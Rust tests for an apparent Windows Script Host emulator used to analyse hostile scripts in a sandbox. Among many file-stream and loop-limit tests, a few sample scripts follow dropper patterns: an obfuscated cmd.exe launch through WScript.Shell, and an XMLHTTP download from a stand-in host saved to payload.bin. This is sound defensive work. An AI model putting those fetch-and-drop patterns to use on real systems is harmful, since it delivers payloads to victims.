            ScriptLanguage::VBScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["data"]);
}

#[test]
fn vbscript_discarded_streams_inside_a_loop_release_capacity() {
    let mut host = VirtualHost::new(AnalysisLimits {
        max_open_virtual_files: 1,
        ..AnalysisLimits::default()
    });
    host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
    let result = WindowsScriptEmulator::new()
        .emulate(
            r#"Set f = CreateObject("Scripting.FileSystemObject")
For i = 1 To 3
Set input = f.OpenTextFile("C:\file.txt", 1)
Set input = Nothing
Next
Set input = f.OpenTextFile("C:\file.txt", 1)
WScript.Echo input.ReadAll()
input.Close"#,
            ScriptLanguage::VBScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["data"]);
}

#[test]
fn collection_preserves_streams_held_in_function_arguments() {
    let mut host = VirtualHost::new(AnalysisLimits {
        max_open_virtual_files: 1,
        ..AnalysisLimits::default()
    });
    host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
    let result = WindowsScriptEmulator::new().emulate(
        r#"var f = new ActiveXObject("Scripting.FileSystemObject");
function consume(first, second) {}
consume(f.OpenTextFile("C:\\file.txt", 1), f.OpenTextFile("C:\\file.txt", 1));"#,
        ScriptLanguage::JScript,
        ScriptHost::CScript,
        &[] as &[String],
        &mut host,
        0,
    );
    assert!(matches!(
        result,
        Err(ScriptError::Host(emulator_core::HostError::FileHandleLimit))
    ));
}

#[test]
fn top_level_collection_preserves_shadowed_function_arguments() {
    let mut host = host();
    host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
    let result = WindowsScriptEmulator::new()
        .emulate(
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
var input = f.OpenTextFile("C:\\file.txt", 1);
function other(input) { var x = 1; }
other(null); WScript.Echo(input.ReadAll()); input.Close();"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["data"]);
}

#[test]
fn text_stream_in_array_remains_open_across_submissions() {
    let mut host = host();
    host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
    let mut emulator = WindowsScriptEmulator::new();
    emulator
        .emulate(
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
var files = [f.OpenTextFile("C:\\file.txt", 1)];"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    host.move_file(
        r"C:\file.txt",
        r"C:\moved.txt",
        emulator_core::Engine::Runbox,
        0,
    )
    .unwrap();
    let result = emulator
        .emulate(
            "WScript.Echo(files[0].ReadAll()); files[0].Close();",
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["data"]);
}

#[test]
fn text_stream_reads_across_chunk_and_utf8_boundaries() {
    let mut host = host();
    let mut bytes = vec![b'a'; 4095];
    bytes.extend_from_slice(b"\r\n");
    bytes.extend_from_slice("é".as_bytes());
    bytes.extend_from_slice(&[0xff, b'x', b'\n']);
    host.add_virtual_file(r"C:\file.txt", &bytes).unwrap();
    let result = WindowsScriptEmulator::new()
        .emulate(
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
var input = f.OpenTextFile("C:\\file.txt", 1);
WScript.Echo(input.ReadLine().length);
WScript.Echo(input.Read(1));
WScript.Echo(input.Read(1));
WScript.Echo(input.ReadLine());
WScript.Echo(input.AtEndOfStream);
input.Close();"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["4095", "é", "�", "x", "true"]);
}

#[test]
fn text_stream_eof_rejects_a_different_host() {
    let mut host = host();
    host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
    let mut emulator = WindowsScriptEmulator::new();
    emulator
        .emulate(
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
var input = f.OpenTextFile("C:\\file.txt", 1);"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    let mut other = VirtualHost::new(AnalysisLimits::default());
    let result = emulator.emulate(
        "WScript.Echo(input.AtEndOfStream);",
        ScriptLanguage::JScript,
        ScriptHost::CScript,
        &[] as &[String],
        &mut other,
        0,
    );
    assert!(matches!(result, Err(ScriptError::Runtime(_))));
    let result = emulator
        .emulate(
            "WScript.Echo(input.ReadAll()); input.Close();",
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["data"]);
}

#[test]
fn text_stream_close_rejects_a_different_host_without_closing_original() {
    for mode in [1, 2] {
        let mut host = host();
        host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
        let mut emulator = WindowsScriptEmulator::new();
        let source = format!(
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
var stream = f.OpenTextFile("C:\\file.txt", {mode});"#
        );
        emulator
            .emulate(
                &source,
                ScriptLanguage::JScript,
                ScriptHost::CScript,
                &[] as &[String],
                &mut host,
                0,
            )
            .unwrap();
        let mut other = VirtualHost::new(AnalysisLimits::default());
        let result = emulator.emulate(
            "stream.Close();",
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut other,
            0,
        );
        assert!(matches!(result, Err(ScriptError::Runtime(_))));
        let source = if mode == 1 {
            "WScript.Echo(stream.ReadAll()); stream.Close();"
        } else {
            r#"stream.Write("new"); stream.Close();"#
        };
        let result = emulator
            .emulate(
                source,
                ScriptLanguage::JScript,
                ScriptHost::CScript,
                &[] as &[String],
                &mut host,
                0,
            )
            .unwrap();
        if mode == 1 {
            assert_eq!(result.stdout, ["data"]);
        } else {
            assert_eq!(host.virtual_file(r"C:\file.txt"), Some(b"new".as_slice()));
        }
    }
}

#[test]
fn jscript_open_write_stream_survives_file_rename() {
    let mut host = host();
    let mut emulator = WindowsScriptEmulator::new();
    emulator
        .emulate(
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
var output = f.CreateTextFile("C:\\old.txt"); output.Write("first");"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    host.move_file(
        r"C:\old.txt",
        r"C:\new.txt",
        emulator_core::Engine::Runbox,
        0,
    )
    .unwrap();
    emulator
        .emulate(
            r#"output.Write("second"); output.Close();"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(
        host.virtual_file(r"C:\new.txt"),
        Some(b"firstsecond".as_slice())
    );
    assert!(host.virtual_file(r"C:\old.txt").is_none());
    assert!(host.snapshot().trace.iter().any(|event| {
        event.kind == emulator_core::EventKind::FileWrite
            && event.engine == emulator_core::Engine::Wscript
            && event.data.get("bytes").is_some_and(|bytes| bytes == "6")
    }));
}

#[test]
fn jscript_write_to_unlinked_stream_is_retained_as_evidence() {
    let mut host = host();
    let mut emulator = WindowsScriptEmulator::new();
    emulator
        .emulate(
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
var output = f.CreateTextFile("C:\\old.txt"); output.Write("first");
f.DeleteFile("C:\\old.txt"); output.Write("second"); output.Close();"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert!(host.virtual_file(r"C:\old.txt").is_none());
    let write = &host.unlinked_file_writes()[0];
    assert_eq!(
        host.unlinked_file_write_content(write.id).unwrap(),
        Some(b"firstsecond".to_vec())
    );
}

#[test]
fn append_stream_uses_current_end_after_move_and_external_write() {
    let mut host = host();
    host.add_virtual_file(r"C:\old.txt", b"first").unwrap();
    let mut emulator = WindowsScriptEmulator::new();
    emulator
        .emulate(
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
var output = f.OpenTextFile("C:\\old.txt", 8);"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    host.move_file(
        r"C:\old.txt",
        r"C:\new.txt",
        emulator_core::Engine::Runbox,
        0,
    )
    .unwrap();
    host.write_file(
        r"C:\new.txt",
        b"-external",
        true,
        emulator_core::Engine::Runbox,
        0,
    )
    .unwrap();
    emulator
        .emulate(
            r#"output.Write("-stream"); output.Close();"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(
        host.virtual_file(r"C:\new.txt"),
        Some(b"first-external-stream".as_slice())
    );
}

#[test]
fn handle_limit_does_not_truncate_or_create_write_streams() {
    for script in [
        r#"f.CreateTextFile("C:\\existing.txt");"#,
        r#"f.OpenTextFile("C:\\existing.txt", 2);"#,
        r#"f.CreateTextFile("C:\\new.txt");"#,
        r#"f.OpenTextFile("C:\\new.txt", 8, true);"#,
    ] {
        let mut host = VirtualHost::new(AnalysisLimits {
            max_open_virtual_files: 0,
            ..AnalysisLimits::default()
        });
        host.add_virtual_file(r"C:\existing.txt", b"original")
            .unwrap();
        let source =
            format!(r#"var f = new ActiveXObject("Scripting.FileSystemObject"); {script}"#);
        let result = WindowsScriptEmulator::new().emulate(
            &source,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        );
        assert!(matches!(
            result,
            Err(ScriptError::Host(emulator_core::HostError::FileHandleLimit))
        ));
        assert_eq!(
            host.virtual_file(r"C:\existing.txt"),
            Some(b"original".as_slice())
        );
        assert!(host.virtual_file(r"C:\new.txt").is_none());
    }
}

#[test]
fn unlinked_write_that_fills_evidence_budget_is_retained() {
    let mut host = VirtualHost::new(AnalysisLimits {
        max_total_evidence_bytes: 16,
        ..AnalysisLimits::default()
    });
    let result = WindowsScriptEmulator::new().emulate(
        r#"var f = new ActiveXObject("Scripting.FileSystemObject");
var output = f.CreateTextFile("C:\\old.txt"); output.Write("first");
f.DeleteFile("C:\\old.txt"); output.Write("second");"#,
        ScriptLanguage::JScript,
        ScriptHost::CScript,
        &[] as &[String],
        &mut host,
        0,
    );
    assert!(matches!(
        result,
        Err(ScriptError::Host(emulator_core::HostError::EvidenceLimit))
    ));
    let write = &host.unlinked_file_writes()[0];
    assert_eq!(
        host.unlinked_file_write_content(write.id).unwrap(),
        Some(b"firstsecond".to_vec())
    );
}

#[test]
fn cloned_emulators_keep_independent_stream_positions_after_close() {
    let mut host = host();
    host.add_virtual_file(r"C:\file.txt", "aéc".as_bytes())
        .unwrap();
    let mut original = WindowsScriptEmulator::new();
    let execute = |emulator: &mut WindowsScriptEmulator, host: &mut VirtualHost, source: &str| {
        emulator
            .emulate(
                source,
                ScriptLanguage::JScript,
                ScriptHost::CScript,
                &[] as &[String],
                host,
                0,
            )
            .unwrap()
    };
    let result = execute(
        &mut original,
        &mut host,
        r#"var f = new ActiveXObject("Scripting.FileSystemObject");
var input = f.OpenTextFile("C:\\file.txt", 1); WScript.Echo(input.Read(1));"#,
    );
    assert_eq!(result.stdout, ["a"]);
    let mut cloned = original.clone();
    let result = execute(
        &mut original,
        &mut host,
        "WScript.Echo(input.Read(1)); input.Close();",
    );
    assert_eq!(result.stdout, ["é"]);
    let result = execute(
        &mut cloned,
        &mut host,
        "WScript.Echo(input.Read(1)); WScript.Echo(input.ReadAll()); input.Close();",
    );
    assert_eq!(result.stdout, ["é", "c"]);
}

#[test]
fn text_stream_create_does_not_mutate_file_when_handle_limit_is_reached() {
    let mut host = VirtualHost::new(AnalysisLimits {
        max_open_virtual_files: 0,
        ..AnalysisLimits::default()
    });
    let result = WindowsScriptEmulator::new().emulate(
        r#"var f = new ActiveXObject("Scripting.FileSystemObject");
f.OpenTextFile("C:\\new.txt", 1, true);"#,
        ScriptLanguage::JScript,
        ScriptHost::CScript,
        &[] as &[String],
        &mut host,
        0,
    );
    assert!(matches!(
        result,
        Err(ScriptError::Host(emulator_core::HostError::FileHandleLimit))
    ));
    assert!(host.virtual_file(r"C:\new.txt").is_none());
}

#[test]
fn jscript_decodes_and_emits_process_intent() {
    let mut host = host();
    let mut emulator = WindowsScriptEmulator::new();
    let result = emulator
        .emulate(
            r#"
            var shell = new ActiveXObject("WScript.Shell");
            var command = ["c","m","d"].join("") + ".exe /c echo safe";
            WScript.Echo(String.fromCharCode(79,75));
            shell.Run(command);
            "#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["OK"]);
    assert_eq!(host.take_process_intents()[0].program, "cmd.exe");
}

#[test]
fn vbscript_functions_and_loops_work() {
    let mut host = host();
    let mut emulator = WindowsScriptEmulator::new();
    let result = emulator
        .emulate(
            r#"
Function Twice(value)
  Twice = value & value
End Function
Dim output
output = ""
For i = 1 To 3
  output = output & i
Next
WScript.Echo Twice(output)
"#,
            ScriptLanguage::VBScript,
            ScriptHost::WScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["123123"]);
}

#[test]
fn xmlhttp_uses_synthetic_response() {
    let mut host = host();
    host.set_default_network_response_text("synthetic");
    let mut emulator = WindowsScriptEmulator::new();
    let result = emulator
        .emulate(
            r#"
var request = new ActiveXObject("MSXML2.XMLHTTP");
request.open("GET", "https://example.invalid/payload", false);
request.send();
WScript.Echo(request.responseText);
"#,
            ScriptLanguage::JScript,
            ScriptHost::WScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["synthetic"]);
}

#[test]
fn xmlhttp_unavailable_response_stops_script() {
    let scripts = [
        (
            ScriptLanguage::JScript,
            r#"
var request = new ActiveXObject("MSXML2.XMLHTTP");
request.open("GET", "https://example.invalid/missing", false);
request.send();
var f = new ActiveXObject("Scripting.FileSystemObject");
f.CreateTextFile("C:\\Temp\\later.txt");
"#,
        ),
        (
            ScriptLanguage::VBScript,
            r#"
Dim request, f
Set request = CreateObject("MSXML2.XMLHTTP")
request.Open "GET", "https://example.invalid/missing", False
request.Send
Set f = CreateObject("Scripting.FileSystemObject")
f.CreateTextFile "C:\Temp\later.txt"
"#,
        ),
    ];
    for (language, script) in scripts {
        let mut host = host();
        let result = WindowsScriptEmulator::new().emulate(
            script,
            language,
            ScriptHost::WScript,
            &[] as &[String],
            &mut host,
            0,
        );
        assert!(matches!(result, Err(ScriptError::Runtime(_))));
        assert!(host.virtual_file(r"C:\Temp\later.txt").is_none());
        assert_eq!(host.snapshot().network_activity.len(), 1);
    }
}

#[test]
fn reopening_xmlhttp_clears_previous_response_and_headers() {
    let mut host = host();
    host.set_network_responder(|request: &emulator_core::NetworkRequest| {
        if request.url.ends_with("/first") {
            assert_eq!(request.headers["X-Test"], "first");
            Ok(Some(emulator_core::NetworkResponse::text("previous")))
        } else {
            assert!(request.headers.is_empty());
            Ok(None)
        }
    });
    let mut emulator = WindowsScriptEmulator::new();
    emulator
        .emulate(
            r#"
var request = new ActiveXObject("MSXML2.XMLHTTP");
request.open("GET", "https://example.invalid/first", false);
request.setRequestHeader("X-Test", "first");
request.send();
request.open("GET", "https://example.invalid/second", false);
request.send();
"#,
            ScriptLanguage::JScript,
            ScriptHost::WScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap_err();
    let result = emulator
        .emulate(
            "WScript.Echo(request.status); WScript.Echo(request.responseText);",
            ScriptLanguage::JScript,
            ScriptHost::WScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["0", ""]);
}

#[test]
fn vbscript_invokes_zero_argument_com_methods() {
    let mut host = host();
    host.set_default_network_response_text("synthetic");
    let mut emulator = WindowsScriptEmulator::new();
    emulator
        .emulate(
            r#"
Dim request, stream
Set request = CreateObject("MSXML2.XMLHTTP")
request.Open "GET", "https://example.invalid/payload", False
request.Send
Set stream = CreateObject("ADODB.Stream")
stream.Type = 1
stream.Open
stream.Write request.ResponseBody
stream.SaveToFile "C:\Temp\payload.bin", 2
"#,
            ScriptLanguage::VBScript,
            ScriptHost::WScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();

    assert_eq!(
        host.read_file(r"C:\Temp\payload.bin", emulator_core::Engine::Wscript, 0),
        Some(b"synthetic".to_vec())
    );
}

#[test]
fn hta_executes_mixed_languages() {
    let mut host = host();
    let mut emulator = WindowsScriptEmulator::new();
    let result = emulator
        .emulate(
            r#"
<html><script>var message = "safe";</script>
<script language="VBScript">WScript.Echo message & " hta"</script></html>
"#,
            ScriptLanguage::JScript,
            ScriptHost::Mshta,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["safe hta"]);
}

#[test]
fn jscript_hex_literals_evaluate_fully() {
    let mut host = host();
    let mut emulator = WindowsScriptEmulator::new();
    let result = emulator
        .emulate(
            "WScript.Echo(0x10 + 0XfF);",
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["271"]);
}

#[test]
fn jscript_trailing_tokens_are_syntax_errors() {
    let mut host = host();
    let mut emulator = WindowsScriptEmulator::new();
    let error = emulator
        .emulate(
            "var x = 1 2;",
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap_err();
    assert!(
        matches!(&error, ScriptError::Syntax(message) if message.contains("unexpected token 2")),
        "{error}"
    );
}

#[test]
fn tokenizer_diagnostics_survive_runtime_preparation() {
    let mut host = host();
    let mut emulator = WindowsScriptEmulator::new();
    let result = emulator
        .emulate(
            "WScript.Echo(1); /* unterminated",
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["1"]);
    assert_eq!(result.diagnostics, ["unterminated block comment"]);
}

fn run_with_loop_limit(
    source: &str,
    language: ScriptLanguage,
    count: usize,
) -> Result<ScriptResult, ScriptError> {
    let mut host = VirtualHost::new(AnalysisLimits {
        max_loop_iterations: 3,
        ..AnalysisLimits::default()
    });
    WindowsScriptEmulator::new().emulate(
        &source
            .replace("COUNT", &count.to_string())
            .replace("LIST", &vec!["0"; count].join(",")),
        language,
        ScriptHost::CScript,
        &[] as &[String],
        &mut host,
        0,
    )
}

#[test]
fn loops_behave_consistently_around_iteration_limit() {
    let cases = [
        (
            ScriptLanguage::JScript,
            "var n = 0; var i = 0; while (i < COUNT) { i++; n++; } WScript.Echo(n);",
        ),
        (
            ScriptLanguage::JScript,
            "var n = 0; for (var i = 0; i < COUNT; i++) { n++; } WScript.Echo(n);",
        ),
        (
            ScriptLanguage::JScript,
            "var n = 0; for (var x in [LIST]) { n++; } WScript.Echo(n);",
        ),
        (
            ScriptLanguage::VBScript,
            "n = 0\nFor i = 1 To COUNT\nn = n + 1\nNext\nWScript.Echo n",
        ),
        (
            ScriptLanguage::VBScript,
            "n = 0\nFor Each x In Array(LIST)\nn = n + 1\nNext\nWScript.Echo n",
        ),
        (
            ScriptLanguage::VBScript,
            "n = 0\nDo While n < COUNT\nn = n + 1\nLoop\nWScript.Echo n",
        ),
        (
            ScriptLanguage::VBScript,
            "n = 0\nWhile n < COUNT\nn = n + 1\nWend\nWScript.Echo n",
        ),
    ];
    for (language, source) in cases {
        for count in [0, 2, 3] {
            let result = run_with_loop_limit(source, language, count)
                .unwrap_or_else(|error| panic!("{source} with {count}: {error}"));
            assert_eq!(result.stdout, [count.to_string()], "{source} with {count}");
        }

        let error = run_with_loop_limit(source, language, 4).unwrap_err();
        assert!(
            matches!(error, ScriptError::LoopLimit { limit: 3 }),
            "{source}: {error}"
        );
    }
}

#[test]
fn jscript_loop_checks_condition_after_last_iteration_once() {
    let result = run_with_loop_limit(
        "var checks = 0; function test() { checks++; return checks <= 3; } \
         while (test()) {} WScript.Echo(checks);",
        ScriptLanguage::JScript,
        0,
    )
    .unwrap();
    assert_eq!(result.stdout, ["4"]);
}

#[test]
fn zero_loop_limit_allows_empty_loops_and_rejects_nonempty_loops() {
    for (language, empty, nonempty) in [
        (
            ScriptLanguage::JScript,
            "while (false) {}",
            "while (true) {}",
        ),
        (
            ScriptLanguage::VBScript,
            "For i = 1 To 0\nNext",
            "For i = 1 To 1\nNext",
        ),
    ] {
        for (source, should_fail) in [(empty, false), (nonempty, true)] {
            let mut host = VirtualHost::new(AnalysisLimits {
                max_loop_iterations: 0,
                ..AnalysisLimits::default()
            });
            let result = WindowsScriptEmulator::new().emulate(
                source,
                language,
                ScriptHost::CScript,
                &[] as &[String],
                &mut host,
                0,
            );
            if should_fail {
                assert!(matches!(result, Err(ScriptError::LoopLimit { limit: 0 })));
            } else {
                assert!(result.is_ok(), "{result:?}");
            }
        }
    }
}
#[test]
fn jscript_arrays_and_objects_share_identity_through_aliases() {
    let mut host = host();
    let mut emulator = WindowsScriptEmulator::new();
    let result = emulator
        .emulate(
            r#"
var a = [1, 2];
var b = a;
var n = b.push(3);
WScript.Echo(a.length, n, a.join("-"));
var r = a.reverse();
WScript.Echo(a.join("-"), r.join("-"));
r[3] = 0;
WScript.Echo(b.join("-"));
var o = {k: 1};
var p = o;
p.k = 2;
p["z"] = [a];
WScript.Echo(o.k, o.z[0].length);
a.push(a);
WScript.Echo(b.length, a + "");
"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(
        result.stdout,
        ["3 3 1-2-3", "3-2-1 3-2-1", "3-2-1-0", "2 4", "5 3,2,1,0,"]
    );
}

#[test]
fn cloned_emulators_have_independent_cyclic_objects() {
    fn assert_send_sync<T: Send + Sync>() {}
    assert_send_sync::<WindowsScriptEmulator>();

    let mut host = host();
    let mut original = WindowsScriptEmulator::new();
    original
        .emulate(
            "var a = [1]; var b = a; var o = {}; a.push(o); o.back = a;",
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    let mut cloned = original.clone();
    original
        .emulate(
            "a.push(3);",
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    drop(original);
    let result = cloned
        .emulate(
            "b.push(4); WScript.Echo(a.length, o.back.length, a[2]);",
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["3 3 4"]);
}

#[test]
fn cyclic_array_conversion_and_stream_write_terminate() {
    let mut host = host();
    let mut emulator = WindowsScriptEmulator::new();
    let result = emulator
        .emulate(
            r#"var a = []; a.push(a); WScript.Echo(a.join(",")); WScript.Echo(a.item(a));
               var s = new ActiveXObject("ADODB.Stream"); s.Open(); s.Write(a);
               a.length = a; WScript.Echo(a.length);"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["", "", "0"]);
}
